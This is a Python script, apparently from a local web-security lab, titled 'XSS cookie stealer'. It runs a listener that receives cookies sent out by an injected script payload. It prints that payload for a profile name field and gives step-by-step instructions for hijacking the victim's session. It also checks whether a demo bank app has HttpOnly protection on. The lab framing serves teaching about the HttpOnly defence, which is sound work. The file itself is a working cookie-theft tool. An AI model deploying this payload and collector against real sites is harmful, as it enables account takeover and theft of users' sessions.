import http.server
import socketserver
import urllib.parse
import requests

PORT = 8000
# Track if secure mode is on/off
secure_mode_status = "Unknown"

def check_secure_mode():
    """Check if the bank is in secure mode"""
    global secure_mode_status
    try:
        r = requests.get("http://127.0.0.1:5000", timeout=2)
        if "Secure Mode ON" in r.text:
            secure_mode_status = "ON (Protected)"
        elif "Vulnerable Mode OFF" in r.text:
            secure_mode_status = "OFF (Vulnerable)"
        else:
            secure_mode_status = "Unknown"
    except:
        secure_mode_status = "Cannot reach server"

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        # Check current mode before processing
        check_secure_mode()
        
        print("\n" + "="*70)
        print("🔴 INCOMING REQUEST")
        print("="*70)
        print(f"📍 URL: {self.path}")
        
        # Parse the URL to extract cookie
        parsed = urllib.parse.urlparse(self.path)
        query = urllib.parse.parse_qs(parsed.query)
        
        # Display current security mode status
        print("\n" + "-"*50)
        print(f"🛡️ CURRENT SECURITY MODE: {secure_mode_status}")
        print("-"*50)
        
        if 'cookie' in query and query['cookie'][0]:
            cookie_value = query['cookie'][0]
            
            if "OFF (Vulnerable)" in secure_mode_status:
                # Vulnerable Mode - Cookie is readable and stolen
                print("\n" + "🔥"*30)
                print("✅✅✅ COOKIE STOLEN! ✅✅✅")
                print("🔥"*30)
                print("\n⚠️ VULNERABLE MODE: Cookies are NOT protected!")
                print("   JavaScript can read document.cookie")
                print("\n📋 STOLEN COOKIE VALUE:")
                print("="*60)
                print(f"{cookie_value}")
                print("="*60)
                print("\n📌 TO HIJACK SESSION:")
                print("   1. Copy the cookie value above")
                print("   2. Open browser → F12 → Application → Cookies")
                print("   3. Replace 'session' cookie value")
                print("   4. Refresh → You are now the victim!")
            else:
                # Secure Mode - Cookie should not be readable
                print("\n" + "🔒"*30)
                print("❌❌❌ COOKIE PROTECTED! ❌❌❌")
                print("🔒"*30)
                print("\n✅ SECURE MODE: Cookies are protected with HttpOnly flag!")
                print("   JavaScript CANNOT read document.cookie")
                print(f"\n📋 Received data: {cookie_value[:50]}...")
                print("\n⚠️ This is NOT the actual cookie. XSS attack FAILED!")
                print("   The cookie is protected from JavaScript access.")
        else:
            print("\n⚠️ No cookie parameter found in request")
            print("   Make sure your payload is correct:")
            print("   <script>new Image().src='http://127.0.0.1:8000/?cookie='+document.cookie;</script>")
        
        print("\n" + "="*70)
        
        # Send response
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(b"OK")
    
    def log_message(self, format, *args):
        pass

print("\n" + "="*70)
print("   🔐 XSS COOKIE STEALER - WITH MODE DETECTION")
print("="*70)
print(f"📡 Listener running on: http://127.0.0.1:{PORT}")
print("\n📝 PAYLOAD TO INJECT (Profile → Name field):")
print(f"   <script>new Image().src='http://127.0.0.1:{PORT}/?cookie='+document.cookie;</script>")
print("\n" + "-"*50)
print("HOW IT WORKS:")
print("-"*50)
print("🔓 VULNERABLE MODE (OFF):")
print("   → Cookie will be STOLEN and displayed")
print("   → XSS attack SUCCEEDS")
print("\n🔒 SECURE MODE (ON):")
print("   → Cookie is PROTECTED (HttpOnly)")
print("   → XSS attack FAILS")
print("   → Listener shows protection message")
print("\n" + "="*70)
print("⏳ Waiting for victim to trigger XSS...")
print("="*70 + "\n")

with socketserver.TCPServer(("", PORT), Handler) as httpd:
    httpd.serve_forever()